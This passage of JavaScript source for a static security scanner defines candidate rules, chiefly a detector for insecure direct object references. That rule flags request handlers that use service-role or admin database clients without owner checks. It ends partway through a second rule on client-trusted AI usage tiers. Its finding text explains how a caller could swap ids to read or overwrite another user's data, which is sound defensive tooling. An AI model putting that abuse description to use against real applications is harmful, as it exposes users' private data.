// Recall rules (9 Dec 2026): five candidate rules for real issues the other rules missed entirely,
// found by a hand audit of repositories where Caelo reported nothing. Status: CANDIDATE. None of them
// runs by default; a scan runs them only when it asks for candidates (scanDir option `candidates`, or
// CAELO_CANDIDATE_RULES), exactly like lib/candidate-rules.js. A rule moves to the default set only
// after it reaches 70% or more precision on projects it was not tuned on.
//
// Like the other rules, every check is a deterministic match over one file's text. Nothing here runs
// project code, calls a network service or uses a model. Each rule runs inside its own try/catch, so
// one rule failing on one file can never stop a scan or hide another rule's findings.
//
// Every finding is an outcome: `why` starts with "Risk: " and `fix` starts with "Fix: " and contains
// "Prove it: ".
import { NOT_SERVED_RE, CODE_FILE_RE, lineCounter } from "./rules.js";
import { COURSE_PATH_RE } from "./candidate-rules.js";

export const RECALL_RULES = Object.freeze([
  "idor.admin-read-by-client-id",
  "ai-spend.client-trusted-tier",
  "agent.fake-approval-tool",
  "mcp.auth-default-off",
  "agent.tool-arg-to-exec",
]);

/**
 * Which recall rules a scan runs: null for none, or a Set of ids. Same switch as candidateSelection:
 * true, "1", "all" or "true" for every rule; a list or comma string of ids or family prefixes.
 */
export function recallSelection(option, env = process.env.CAELO_CANDIDATE_RULES) {
  const raw = option === undefined || option === null ? env : option;
  if (raw === undefined || raw === null || raw === false || raw === "" || raw === "0") return null;
  if (raw === true || raw === "1" || raw === "all" || raw === "true") return new Set(RECALL_RULES);
  const ids = (Array.isArray(raw) ? raw : String(raw).split(",")).map((s) => String(s).trim()).filter(Boolean);
  const picked = new Set();
  for (const id of ids) {
    if (id === "all") return new Set(RECALL_RULES);
    for (const r of RECALL_RULES) if (r === id || r.startsWith(id + ".")) picked.add(r);
  }
  return picked.size ? picked : null;
}

// ---- Text helpers --------------------------------------------------------------------------------
const MAX_LINE = 3000;
const hasLongLine = (text) => text.split("\n").some((l) => l.length > MAX_LINE);
// Throwaway folders, one-off test scripts, deliberately vulnerable labs and benchmarks never serve traffic.
const SKIP_PATH_RE =
  /(?:^|\/)(?:scratch|tmp|temp|sandbox|experiments?|prototypes?|archive|old|backup|labs?|ctf|vulnerable|vulnerabilities|challenges?|exploits?|attacks?|poc|payloads?|bench|evals?|testdata|test_data|notebooks?)\/|(?:^|\/)[\w.-]*(?:tutorials?|courses?|books?|lessons?|workshops?|bootcamp|homework|assignments?|archive|backups?)[\w.-]*\/|(?:^|\/)test[_-][^/]*$|[_-]test\.[a-z]+$|(?:^|\/)conftest\.py$/i;

/** Index just after the bracket that closes the one at `open`, skipping strings; -1 when unbalanced. */
function closeOf(text, open, max = 30000) {
  const pairs = { "(": ")", "[": "]", "{": "}" };
  const stack = [pairs[text[open]]];
  const end = Math.min(text.length, open + max);
  for (let i = open + 1; i < end; i++) {
    const c = text[i];
    if (c === '"' || c === "'" || c === "`") {
      for (i++; i < end && text[i] !== c; i++) if (text[i] === "\\") i++;
      continue;
    }
    if (pairs[c]) stack.push(pairs[c]);
    else if (c === ")" || c === "]" || c === "}") {
      if (c !== stack.pop()) return -1;
      if (!stack.length) return i + 1;
    }
  }
  return -1;
}
const inner = (text, open, max) => {
  const e = closeOf(text, open, max);
  return e < 0 ? text.slice(open + 1, open + 1 + Math.min(max || 2000, 2000)) : text.slice(open + 1, e - 1);
};

/** The indented body of the Python def or class whose header starts at `at`. */
function pyBody(text, at) {
  const lineStart = text.lastIndexOf("\n", at - 1) + 1;
  const indent = /^[ \t]*/.exec(text.slice(lineStart))[0].length;
  const lines = text.slice(lineStart).split("\n");
  let len = lines[0].length + 1;
  // A def header can span lines until its closing "):".
  let i = 1;
  if (!/:\s*(?:#.*)?$/.test(lines[0])) for (; i < lines.length && !/\)\s*(?:->[^:]*)?:\s*(?:#.*)?$/.test(lines[i - 1]); i++) len += lines[i].length + 1;
  for (; i < lines.length; i++) {
    const l = lines[i];
    if (l.trim() && /^[ \t]*/.exec(l)[0].length <= indent) break;
    len += l.length + 1;
  }
  return text.slice(lineStart, lineStart + len);
}

/** True when `index` sits in a comment, or inside a quoted string opened earlier on the same line. */
function quotedOnLine(text, index) {
  const start = text.lastIndexOf("\n", index - 1) + 1;
  const before = text.slice(start, index);
  if (/^\s*(?:\/\/|#|\*|\/\*)/.test(before)) return true;
  let q = null;
  for (let i = 0; i < before.length; i++) {
    const c = before[i];
    if (c === "\\") { i++; continue; }
    if (q) { if (c === q) q = null; }
    else if (c === '"' || c === "'" || c === "`") q = c;
  }
  // Inside a template literal's ${...} is code; a plain quoted string is data.
  if (q === "`") return !/\$\{[^}]*$/.test(before);
  return q === "'" || q === '"';
}

const escRe = (s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
const refRe = new Map();
/** Code only: string text is dropped, template literal ${...} parts are kept. */
function codeOnly(expr) {
  return expr
    .replace(/`(?:\\.|[^`\\])*`/g, (t) => (t.match(/\$\{[^}]*\}/g) || []).join(" "))
    .replace(/(["'])(?:\\.|(?!\1)[^\\\n])*\1/g, '""');
}
function refsAny(expr, names) {
  for (const n of names) {
    let re = refRe.get(n);
    if (!re) { re = new RegExp(`(?<![\\w$.])${escRe(n)}(?![\\w$])`); refRe.set(n, re); }
    if (re.test(expr)) return n;
  }
  return null;
}

/** Names assigned (directly or by destructuring) from an expression that `seed` accepts, to a fixpoint. */
function derived(body, seed, python, start = []) {
  const names = new Set(start);
  const assigns = [];
  const re = python
    ? /^[ \t]*([A-Za-z_][\w]*(?:\s*,\s*[A-Za-z_][\w]*)*)\s*(?::\s*[^=\n]{1,60})?=(?!=)\s*([^\n]{1,400})/gm
    : /(?:const|let|var)\s+(\{[^}]{0,400}\}|\[[^\]]{0,200}\]|[A-Za-z_$][\w$]*)\s*(?::\s*[^=;\n]{1,80})?=(?!=)\s*([^;\n]{1,400})/g;
  for (const m of body.matchAll(re)) {
    const lhs = m[1].replace(/^[{[]|[}\]]$/g, "").split(",").map((p) => {
      const parts = p.split(":");
      return parts[parts.length - 1].split("=")[0].replace(/\.\.\./, "").trim();
    }).filter((n) => /^[A-Za-z_$][\w$]*$/.test(n));
    assigns.push({ lhs, rhs: m[2] });
  }
  // Loop variables over a tainted collection: for (const x of xs) / for x in xs.
  for (const m of body.matchAll(python ? /\bfor\s+([A-Za-z_]\w*(?:\s*,\s*[A-Za-z_]\w*)*)\s+in\s+([^\n:]{1,200}):/g : /\bfor\s*\(\s*(?:const|let|var)\s+(\{[^}]{0,200}\}|[A-Za-z_$][\w$]*)\s+of\s+([^)]{1,200})\)/g)) {
    assigns.push({ lhs: m[1].replace(/^\{|\}$/g, "").split(",").map((p) => p.split(":").pop().trim()).filter(Boolean), rhs: m[2] });
  }
  // Callback parameters over a tainted array: xs.map((x) => ...).
  if (!python) for (const m of body.matchAll(/([\w$.?]+)\s*\.\s*(?:map|forEach|filter|flatMap)\s*\(\s*(?:async\s*)?\(?\s*([A-Za-z_$][\w$]*)/g)) assigns.push({ lhs: [m[2]], rhs: m[1] });
  for (let pass = 0; pass < 4; pass++) {
    let grew = false;
    for (const a of assigns) {
      if (a.lhs.every((n) => names.has(n))) continue;
      if (seed(a.rhs) || refsAny(a.rhs, names)) for (const n of a.lhs) if (!names.has(n)) { names.add(n); grew = true; }
    }
    if (!grew) break;
  }
  return names;
}

// Request handlers: where an HTTP request's own data enters the code.
const HANDLER_START_JS_RE =
  /export\s+(?:async\s+)?function\s+(?:GET|POST|PUT|PATCH|DELETE)\b|export\s+const\s+(?:GET|POST|PUT|PATCH|DELETE)\s*=|\b(?:app|router|api|server|route|routes|r|hono|fastify)\s*\.\s*(?:get|post|put|patch|delete|all|route)\s*\(|Deno\.serve\s*\(|\bserve\s*\(\s*(?:async\s*)?\(|export\s+default\s+(?:async\s+)?function|export\s+default\s+defineEventHandler|defineEventHandler\s*\(|onRequest(?:Post|Get)?\s*=|functions\.https\.onRequest|onCall\s*\(|\bhttpAction\s*\(|(?:mutation|query|action)\s*\(\s*\{|createServerFn\b|['"]use server['"]|export\s+async\s+function\s+\w+\s*\(/g;
const PY_ROUTE_ONE_RE = /^[ \t]*@(?:\w+\.)*(?:get|post|put|patch|delete|route|api_route|websocket)\s*\(/m;
const PY_ROUTE_RE = /^[ \t]*@(?:\w+\.)*(?:get|post|put|patch|delete|route|api_route|websocket)\s*\(([^\n]*)\)\s*\n(?:[ \t]*@[^\n]*\n)*[ \t]*(?:async\s+)?def\s+(\w+)\s*\(/gm;

/** The request handler around `index`: [start, end) of its text, or null when it is not in one. */
function handlerAround(text, index, python) {
  if (python) {
    let best = null;
    for (const m of text.matchAll(PY_ROUTE_RE)) {
      if (m.index > index) break;
      const defAt = m.index + m[0].lastIndexOf("def ");
      const body = pyBody(text, defAt);
      const start = text.lastIndexOf("\n", defAt - 1) + 1;
      if (index < start + body.length) best = { start: m.index, end: start + body.length, route: m[1], params: pyParams(text, defAt) };
    }
    return best;
  }
  let start = -1;
  let next = text.length;
  for (const m of text.matchAll(HANDLER_START_JS_RE)) {
    if (m.index <= index) start = m.index;
    else { next = m.index; break; }
  }
  if (start < 0) return null;
  return { start, end: Math.min(next, start + 20000), params: [] };
}

function pyParams(text, defAt) {
  const open = text.indexOf("(", defAt);
  const raw = inner(text, open, 3000);
  return raw.split(",").map((p) => p.trim()).filter((p) => p && !/Depends\s*\(|Security\s*\(|^(?:self|cls|request|req|db|session|background_tasks)\b/.test(p) && !/:\s*(?:Session|AsyncSession|Request|BackgroundTasks|User|\w*User\w*)\b/.test(p))
    .map((p) => p.split(/[:=]/)[0].replace(/^\*+/, "").trim()).filter((p) => /^[A-Za-z_]\w*$/.test(p));
}

// Values a client chose: the request body, query, path parameters, headers it can set.
const REQ_JS_RE =
  /\b(?:req|request|ctx\.request|c\.req|evt)\s*\.\s*(?:body|query|params|json\s*\(|formData\s*\(|param\s*\(|valid\s*\(|query\s*\()|\bevent\s*\.\s*(?:body|queryStringParameters|pathParameters)\b|\bsearchParams\s*\.\s*get\s*\(|(?<![\w$.])(?:params|context\.params|ctx\.params|props\.params)\s*\.\s*\w+|\(await\s+params\)|\bawait\s+params\b|\bgetQuery\s*\(|\breadBody\s*\(|\bgetRouterParam\s*\(/;
const REQ_PY_RE = /\brequest\s*\.\s*(?:args|form|json|get_json\s*\(|query_params|path_params|values|files|data|GET|POST)\b|\bawait\s+request\.json\s*\(/;

// ---- Rule 1: idor.admin-read-by-client-id ------------------------------------------------------------
const OWNER_KEY = String.raw`(?:user_?id|userId|owner_?id|ownerId|tenant_?id|tenantId|org_?id|orgId|organization_?id|organizationId|workspace_?id|workspaceId|team_?id|teamId|account_?id|accountId|company_?id|companyId|customer_?id|customerId|merchant_?id|merchantId|store_?id|storeId|shop_?id|shopId|business_?id|businessId|brand_?id|brandId|household_?id|householdId|clinic_?id|clinicId|school_?id|schoolId|created_by|createdBy|author_?id|authorId|member_?id|memberId|profile_?id|profileId|uid|user|owner)`;
// The row or object is tied to the signed-in user somewhere in the handler.
const OWNED_RE = new RegExp(
  [
    String.raw`\.(?:eq|match|filter|in|where|contains)\s*\(\s*\{?\s*['"\`]?${OWNER_KEY}['"\`]?`,
    String.raw`\b${OWNER_KEY}['"]?\s*(?::|==|===|!==|!=|=|\s+IS\s)\s*[^,\n]{0,80}?\b(?:user|session|auth|currentUser|current_user|me|claims|decoded|token|caller|requester|agent|actor|uid|sub|viewer|principal|identity|ctx\.state|locals|g\.user)`,
    String.raw`\b(?:user|session|auth|currentUser|current_user|me|claims|decoded|token|caller|agent|actor|requester|uid|viewer|principal|identity)\w*(?:\??\.|\[['"])\w*(?:id|Id|ID|uid|sub)\b['"]?\]?\s*(?:!==|===|!=|==|in\b|not in\b)`,
    String.raw`(?:!==|===|!=|==)\s*(?:user|session|auth|currentUser|current_user|me|claims|decoded|caller|agent|actor|requester|uid|viewer|principal|identity)\w*(?:\??\.|\[['"])\w*(?:id|Id|ID|uid|sub)\b`,
    String.raw`auth\.uid\(\)|request\.auth\.uid`,
    // A filter on any column whose value is the authenticated caller's own field: .in('projectId', auth.projectIds).
    String.raw`\.(?:eq|match|filter|in|contains)\s*\(\s*['"\x60][\w.]+['"\x60]\s*,\s*(?:auth|session|user|currentUser|current_user|caller|agent|actor|me|principal|identity|claims|viewer|requester)\w*\s*(?:\?\.|\.)\s*\w+`,
    // A role check helper: callerCanAdmin(room), canEdit(doc).
    String.raw`\b[A-Za-z_$]*[cC]an(?:Admin|Edit|Manage|Write|Delete|Modify|Update|Moderate)[A-Za-z_$]*\s*\(`,
    String.raw`\$\{\s*(?:user|session|auth|currentUser|current_user|uid|userId|user_id)\b[^}]{0,30}\}\s*/`,
    String.raw`f["'][^"'\n]*\{\s*(?:user|current_user|uid|user_id)\b[^}]{0,30}\}/`,
    String.raw`\.startsWith\s*\(\s*(?:\`\$\{)?\s*(?:user|session|uid|userId|user_id)`,
    // An access-check helper (getMerchantAccess, has_permission, assertOwnership...).
    String.raw`\b(?:canAccess|can_access|authorize\w*|authorise\w*|requireMember\w*|assertMember\w*|isMember|is_member|getAccessible\w*|[A-Za-z_$]*(?:Access|_access|Permission|_permission|Permissions|_permissions|Membership|_membership|Owner|_owner|Ownership|_ownership|Authorized|_authorized|Allowed|_allowed)[A-Za-z_$]*)\s*\(`,
    // Any call that is handed the session user's id first: check(user.id, row.owner).
    String.raw`[A-Za-z_$][\w$]*\s*\(\s*(?:await\s+)?(?:user|session\.user|auth\.user|currentUser|current_user|ctx\.user|req\.user|request\.user|g\.user)\s*(?:\?\.|\.)\s*(?:id|uid|sub|user_id|userId)\b\s*,`,
    // A lookup scoped by an owner first: loadBot(orgId, botId), getProject(userId, id).
    String.raw`[A-Za-z_$][\w$]*\s*\(\s*(?:await\s+)?(?:[\w$]+\??\.)*${OWNER_KEY}\s*,`,
    // A helper that checks a token, signature or session tied to the record: assertIntakePublicToken(id, t).
    String.raw`\b(?:assert|verify|validate|check|require|ensure)[A-Za-z_$]*(?:Token|Auth|Signature|Session|Link|Owned|Owner|Access)[A-Za-z_$]*\s*\(`,
    String.raw`\b[A-Za-z_$]*(?:Owned|_owned)[A-Za-z_$]*\s*\(`,
  ].join("|"),
);
// The handler is gated to staff, is a machine-to-machine call with its own secret, or a payment
// provider callback verified with the provider.
const PRIVILEGED_RE =
  /isAdmin|is_admin|requireAdmin|require_admin|adminOnly|admin_required|verifyAdmin|checkAdmin|ensureAdmin|assertAdmin|is_superuser|is_staff|role['"]?\]?\s*[!=]==?\s*['"](?:admin|owner|superadmin|super_admin)['"]|['"](?:admin|superadmin)['"]\s*(?:\)|in\b|===|==)|CRON_SECRET|INTERNAL_\w*(?:KEY|SECRET|TOKEN)|\w+_WEBHOOK_SECRET|webhook|verify_?signature|verifySignature|constructEvent|svix|x-api-key|SERVICE_\w*SECRET|ADMIN_\w*(?:KEY|SECRET|TOKEN|PASSWORD)|[!=]==?\s*(?:process\.env|Deno\.env\.get\(|os\.environ|os\.getenv\(|settings\.)\s*\.?\s*['"]?\w*(?:KEY|SECRET|TOKEN)|paypal|razorpay|paystack|checkout\.sessions|paymentIntents|payment_intent/i;
// An id that is itself the access grant (a share link, an invite code, a tracking number) is not a guessable key.
// A session id is handed only to that session's participant and is random: it is the access grant.
const CAPABILITY_KEY_RE = /token|code|secret|hash|slug|invite|share|public|magic|nonce|otp|signature|handle|username|email|reference|tracking|confirmation|session/i;
const ID_NAME_RE = /(?:^|_|[a-z])(?:id|Id|ID|ids|Ids|path|Path|key|Key|file|File|filename|fileName|uuid|object|name)$|^(?:id|ids|path|key|file|filename|uuid|object_?name|objectName|name)$/;

const SUPA_ADMIN_KEY_RE = /SERVICE_ROLE|SERVICE_KEY|service_role|serviceRole|SECRET_KEY|SUPABASE_SECRET/;
const FIREBASE_ADMIN_RE = /from\s+['"]firebase-admin(?:\/[\w-]+)?['"]|require\(\s*['"]firebase-admin|import\s+firebase_admin|from\s+firebase_admin\b/;
const POOL_RE = /new\s+(?:pg\.)?Pool\s*\(|createPool\s*\(|\bpostgres\s*\(\s*(?:process|Deno|env|DATABASE|connectionString)|neon\s*\(|asyncpg\.create_pool|psycopg2?\.connect|psycopg\.connect|mysql\.connector\.connect|pymysql\.connect|sqlite3\.connect|aiosqlite\.connect/;

/** Names that hold a service role or admin client in this file. */
function adminClients(text) {
  const names = new Set();
  // Variables that hold the service role key: const key = Deno.env.get('SUPABASE_SERVICE_ROLE_KEY').
  const keyVars = [...text.matchAll(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=[^;\n]{0,160}/g)].filter((m) => SUPA_ADMIN_KEY_RE.test(m[0])).map((m) => m[1]);
  const keyRe = keyVars.length ? new RegExp(String.raw`\b(?:${keyVars.map(escRe).join("|")})\b`) : null;
  const isAdminArgs = (args) => SUPA_ADMIN_KEY_RE.test(args) || (keyRe && keyRe.test(args));
  for (const m of text.matchAll(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*(?::[^=]{1,80})?=\s*(?:await\s+)?createClient\s*(?:<[^>]{0,80}>)?\s*\(/g)) {
    const args = inner(text, text.indexOf("(", m.index + m[0].length - 1), 600);
    if (isAdminArgs(args)) names.add(m[1]);
  }
  // A factory that returns a service role client: function serviceClient() { ... return createClient(url, key) }.
  for (const m of text.matchAll(/\breturn\b[^;\n]{0,80}?\bcreateClient\s*(?:<[^>]{0,80}>)?\s*\(/g)) {
    const args = inner(text, text.indexOf("(", m.index + m[0].length - 1), 600);
    if (!isAdminArgs(args)) continue;
    const before = text.slice(Math.max(0, m.index - 600), m.index);
    const fns = [...before.matchAll(/(?:function\s+([A-Za-z_$][\w$]*)\s*\(|(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:async\s*)?\([^)]*\)\s*(?::[^=]{1,80})?=>)/g)];
    const fn = fns.length ? fns[fns.length - 1][1] || fns[fns.length - 1][2] : null;
    if (!fn) continue;
    for (const c of text.matchAll(new RegExp(String.raw`(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*(?::[^=]{1,80})?=\s*(?:await\s+)?${escRe(fn)}\s*\(`, "g"))) names.add(c[1]);
  }
  for (const m of text.matchAll(/^[ \t]*([A-Za-z_]\w*)\s*(?::[^=\n]{1,60})?=\s*create_client\s*\(([^\n]{0,300})/gm)) if (SUPA_ADMIN_KEY_RE.test(m[2])) names.add(m[1]);
  // A helper or import that names itself admin or service: supabaseAdmin, createAdminClient(), getServiceClient().
  for (const m of text.matchAll(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:await\s+)?([A-Za-z_$][\w$]*(?:Admin|admin|Service|service)[\w$]*)\s*\(/g)) if (/client|supabase|db/i.test(m[2])) names.add(m[1]);
  for (const m of text.matchAll(/\b([A-Za-z_$]*(?:supabaseAdmin|adminClient|adminSupabase|serviceClient|serviceSupabase|supabaseService|supabase_admin|admin_client|service_client|supabaseServiceRole|serviceRoleClient)[\w$]*)\b/gi)) names.add(m[1]);
  return names;
}

const STORAGE_OP_RE = /\.storage\s*\.\s*from\s*\(([^)]{0,120})\)\s*\.\s*(download|remove|createSignedUrl|createSignedUrls|move|copy|update)\s*\(/g;
const FROM_OP_RE = /\.from\s*\(\s*['"`]([\w.-]+)['"`]\s*\)/g;
// Firestore writes by a document id (reads by a random document id are not guessable).
const FIRESTORE_OP_RE = /\.collection\s*\(\s*([^)]{1,80})\)\s*\.\s*doc\s*\(\s*([^)]{1,120})\)\s*\.\s*(update|delete|set)\s*\(/g;
const SQL_KEY_RE = /\bWHERE\b[^;'"`]{0,200}?\b(\w*id|\w*_key|path)\s*=\s*(?:\$\d|\?|%s|:\w+|\$\{)/i;

function scanIdor(rel, text, python, add) {
  const supaAdmin = adminClients(text);
  const fbAdmin = FIREBASE_ADMIN_RE.test(text);
  const pool = POOL_RE.test(text);
  if (!supaAdmin.size && !fbAdmin && !pool) return;
  if (/(?:^|\/)admin\//i.test(rel) || /(?:^|\/)(?:cron|jobs?|workers?|migrations?|seeds?|seed)\//i.test(rel)) return;
  // Netlify deploys functions from netlify/functions (or edge-functions); a file loose in netlify/ is not one.
  if (/(?:^|\/)netlify\/[^/]+\.[cm]?[jt]s$/.test(rel)) return;
  // Course chapters and sample folders are learning material, not a deployed app.
  if (COURSE_PATH_RE.test(rel)) return;
  // Open-tracking and click-tracking endpoints are public by design: the id is in the link that was sent.
  if (/(?:^|\/)(?:track|tracking|pixel|beacon|analytics|telemetry|unsubscribe)\//i.test(rel)) return;
  if (!(python ? REQ_PY_RE.test(text) || PY_ROUTE_ONE_RE.test(text) : REQ_JS_RE.test(text))) return;
  const ops = [];
  // Supabase table reads and writes on an admin client.
  for (const m of text.matchAll(FROM_OP_RE)) {
    const recv = /([A-Za-z_$][\w$]*)\s*(?:\)\s*)?\s*$/.exec(text.slice(Math.max(0, m.index - 80), m.index).replace(/\s*\.\s*schema\s*\([^)]*\)\s*$/, ""));
    if (!recv || !supaAdmin.has(recv[1])) continue;
    const stmtEnd = (() => { const s = text.slice(m.index, m.index + 900); const e = s.search(/;\s*\n|\n\s*\n|\)\s*\n\s*(?:const|let|var|if|return|await)\b/); return e < 0 ? s : s.slice(0, e + 1); })();
    // Table rows: changes only. A read keyed by a random row id is not guessable on its own; storage
    // paths and raw SQL ids (often serial) are kept below.
    if (!/\.(?:update|delete|upsert)\s*\(/.test(stmtEnd)) continue;
    // Any owner column in the same chain ties the row to a user.
    if (new RegExp(String.raw`\.(?:eq|match|in|filter)\s*\(\s*\{?\s*['"\x60]?${OWNER_KEY}['"\x60]?\s*[,:]`).test(stmtEnd)) continue;
    for (const f of stmtEnd.matchAll(/\.(eq|in|match)\s*\(\s*(?:['"`]([\w.]+)['"`]\s*,\s*([^)]{1,120})|\{([^}]{1,200})\})/g)) {
      const col = f[2] || "";
      const val = f[3] || f[4] || "";
      if (col && (!/(?:^|_)id$|Id$|^key$|_key$|path$/.test(col) || CAPABILITY_KEY_RE.test(col))) continue;
      ops.push({ index: m.index, what: `${recv[1]}.from('${m[1]}')${/\.delete\s*\(/.test(stmtEnd) ? ".delete()" : /\.update\s*\(/.test(stmtEnd) ? ".update()" : ".select()"}.${f[1]}('${col || "match"}', ${val.trim().slice(0, 40)})`, val, stmt: stmtEnd });
      break;
    }
  }
  // Supabase storage objects on an admin client.
  for (const m of text.matchAll(STORAGE_OP_RE)) {
    const recv = /([A-Za-z_$][\w$]*)\s*$/.exec(text.slice(Math.max(0, m.index - 60), m.index));
    if (!recv || !supaAdmin.has(recv[1])) continue;
    const args = inner(text, m.index + m[0].length - 1, 600);
    if (/^\s*['"`][^'"`$]*['"`]\s*$/.test(args)) continue;
    ops.push({ index: m.index, what: `${recv[1]}.storage.from(${m[1].trim().slice(0, 30)}).${m[2]}(${args.trim().slice(0, 40)})`, val: args, stmt: args, storage: true });
  }
  if (fbAdmin) for (const m of text.matchAll(FIRESTORE_OP_RE)) {
    const val = m[2] || m[4] || "";
    if (/^\s*['"`][^'"`$]*['"`]\s*$/.test(val)) continue;
    ops.push({ index: m.index, what: m[0].slice(0, 90), val, stmt: text.slice(m.index, m.index + 400) });
  }
  if (pool) for (const m of text.matchAll(/\.(?:query|execute|fetchrow|fetch|fetchval|one|oneOrNone|any|many|maybeOne)\s*\(\s*(f?["'`]{1,3})/g)) {
    const sqlEnd = text.indexOf(m[1].replace(/^f/, ""), m.index + m[0].length);
    if (sqlEnd < 0 || sqlEnd - m.index > 1500) continue;
    const sql = text.slice(m.index + m[0].length, sqlEnd);
    if (!/^\s*(?:SELECT|UPDATE|DELETE)\b/i.test(sql)) continue;
    const k = SQL_KEY_RE.exec(sql);
    if (!k || CAPABILITY_KEY_RE.test(k[1])) continue;
    if (new RegExp(`\\b${OWNER_KEY}\\s*=`, "i").test(sql)) continue;
    const after = text.slice(sqlEnd, sqlEnd + 300);
    // A second key bound to the session user ties the row to them: WHERE id = ? AND recruiter_id = ?, (id, session["user_id"]).
    if (/\bAND\b[^;'"`]{0,80}\w+_id\s*=/i.test(sql) && /^[^;]{0,200}?(?:session\s*\[\s*['"]user|session\.get\s*\(\s*['"]user|current_user|g\.user|req\.user|request\.user|user\.id|userId|user_id)/.test(after)) continue;
    // With no users at all (no session user, login or owner anywhere) there is nothing to own.
    if (!/user_id|userId|current_user|login_required|req\.user|request\.user|session\s*\[\s*['"]user|getUser|auth\.uid|owner/i.test(text)) continue;
    ops.push({ index: m.index, what: `${sql.trim().split(/\s+/).slice(0, 8).join(" ").slice(0, 90)}`, val: sql.includes("${") ? sql : after.slice(0, 200), stmt: sql + after });
  }
  let n = 0;
  const seenHandlers = new Set();
  ops.sort((a, b) => a.index - b.index);
  for (const op of ops) {
    if (n >= 2) break;
    if (quotedOnLine(text, op.index)) continue;
    const h = handlerAround(text, op.index, python);
    // One finding per handler: its first unchecked lookup.
    if (h && seenHandlers.has(h.start)) continue;
    // Code outside any request handler: a helper. Its window is the file around it.
    const win = h ? text.slice(h.start, h.end) : text.slice(Math.max(0, op.index - 3000), op.index + 1500);
    if (PRIVILEGED_RE.test(win) || OWNED_RE.test(win) || OWNED_RE.test(op.stmt)) continue;
    // The key must come from the request: a client-chosen value, not a constant, the session or a server lookup.
    // Outside a route handler, a helper's own `params` argument is not the route's path parameters.
    const reqTest = (s) => {
      const m = (python ? REQ_PY_RE : REQ_JS_RE).exec(s);
      return !!m && (h || python || !/^params\b/.test(m[0]));
    };
    const seed = (rhs) => reqTest(rhs);
    const tainted = derived(win, seed, python, h && h.params ? h.params : []);
    const direct = reqTest(op.val);
    const via = direct ? null : refsAny(op.val, tainted);
    if (!direct && !via) {
      // A storage path from anything the handler did not build from the user's own id is still
      // client-steered when the file reads the request at all and the path is a plain variable chain.
      if (!(op.storage && /^\s*[A-Za-z_$][\w$]*(?:\??\.[A-Za-z_$][\w$]*)+\s*(?:,|$)/.test(op.val) && !/user|session|auth|uid/i.test(op.val))) continue;
    }
    const name = (via || op.val).trim();
    if (CAPABILITY_KEY_RE.test(name.split(/[.\s,(]/).pop() || "")) continue;
    // The handler made this record or file itself earlier in the same request (it uploaded to this
    // path, or inserted the row), or held the key to a fixed set of values: the caller cannot aim it
    // at someone else's data.
    const key = /^[A-Za-z_$][\w$]*/.exec(via || name.replace(/^[[(\s]+/, ""));
    if (key) {
      const k = escRe(key[0]);
      const earlier = text.slice(h ? h.start : Math.max(0, op.index - 3000), op.index);
      // const documentId = document.id, where document is the row this handler just inserted.
      const idOf = new RegExp(String.raw`\b${k}\s*=\s*\(?\s*([A-Za-z_$][\w$]*)(?:\s+as\s+[^)]{1,80})?\)?\s*\??\.\s*id\b`).exec(earlier);
      if (idOf && new RegExp(String.raw`(?:\bdata\s*:\s*${escRe(idOf[1])}\b|\b${escRe(idOf[1])}\s*=)[^;]{0,300}?\.insert\s*\(`).test(earlier)) continue;
      if (new RegExp(String.raw`\.upload\s*\(\s*${k}\b|\.(?:insert|create|upsert)\s*\(\s*[\[{][^;]{0,400}?\bid\s*:\s*${k}\b|\b(?:const|let|var)\s+${k}\s*=\s*[^;\n]{0,120}\b(?:randomUUID|uuidv4|uuid\s*\(|nanoid|cuid|generateId)\b|\/\^[^\n]{0,120}\$\/[a-z]*\.test\s*\(\s*${k}\b|\b${k}\s*\??\.\s*match\s*\(\s*\/\^[^\n]{0,120}\$\/|\.includes\s*\(\s*${k}\s*\)|\b${k}\s+(?:not\s+)?in\s+[\[({A-Z]`).test(earlier)) continue;
    }
    n++;
    if (h) seenHandlers.add(h.start);
    add("idor.admin-read-by-client-id", op.index, {
      title: "Admin database client reads or changes a record picked by the request, with no owner check",
      severity: "high",
      value: `${op.what} with ${via ? `${via} from the request` : "a key taken from the request"}, on a client that bypasses row level security, and no user or owner condition in this handler`,
      why: "Risk: this handler uses a service role or admin client (Supabase service role, Firebase Admin or a raw database connection), which skips row level security and every database rule. It then reads, changes, deletes or downloads the record or file whose id or path the caller sent, without checking that it belongs to the signed-in user. Any signed-in user, or anyone at all if the route is open, can change the id in the request and get or overwrite another user's data (an insecure direct object reference).",
      fix: "Fix: tie the lookup to the user taken from the verified session, never from the request: add the owner condition to the query (.eq('user_id', user.id), WHERE owner_id = $session_user), or read the row first and refuse when row.user_id is not the session user; for storage, build the path from the session user's id or check the object's owner. Better still, use the user's own RLS-scoped client instead of the service role. Prove it: sign in as user A, call this endpoint with an id or path that belongs to user B, and assert a 403 or 404 and that nothing of B's comes back or changes; re-run Caelo and this finding is gone.",
    });
  }
}

// ---- Rule 2: ai-spend.client-trusted-tier ----------------------------------------------------------
const LLM_CALL_RE =
  /chat\.completions\.create|responses\.create|messages\.create|messages\.stream|generateContent(?:Stream)?\s*\(|sendMessage(?:Stream)?\s*\(|streamText\s*\(|generateText\s*\(|generateObject\s*\(|streamObject\s*\(|api\.openai\.com\/v1\/|api\.anthropic\.com\/v1\/|generativelanguage\.googleapis\.com|models\.generate_content|ChatCompletion\.create|openrouter\.ai\/api|api\.groq\.com|api\.deepseek\.com|api\.mistral\.ai|\.invoke\s*\(|\.ainvoke\s*\(|\bcompletion\s*\(|acompletion\s*\(|ollama\.chat|\.chat\.complete\s*\(/;
const TIER_FIELD = String.raw`(?:tier|userTier|user_tier|plan|userPlan|user_plan|planType|plan_type|subscription|subscriptionTier|subscription_tier|subscriptionStatus|subscription_status|subscriptionPlan|subscription_plan|isPro|is_pro|isFree|is_free|isPremium|is_premium|premium|isPaid|is_paid|isSubscribed|is_subscribed|hasSubscription|has_subscription|isSubscriber|accountType|account_type|userType|user_type|membership|credits|creditsLeft|credits_left|creditsRemaining|credits_remaining|remainingCredits|remaining_credits|usageCount|usage_count|usedCount|used_count|messageCount|message_count|requestCount|request_count|quota|remainingQuota|quotaLeft|dailyLimit|daily_limit|isUnlimited|unlimited)`;
const TIER_NAME_RE = new RegExp(`^${TIER_FIELD}$`);

function tierSources(win, python, params = []) {
  const out = [];
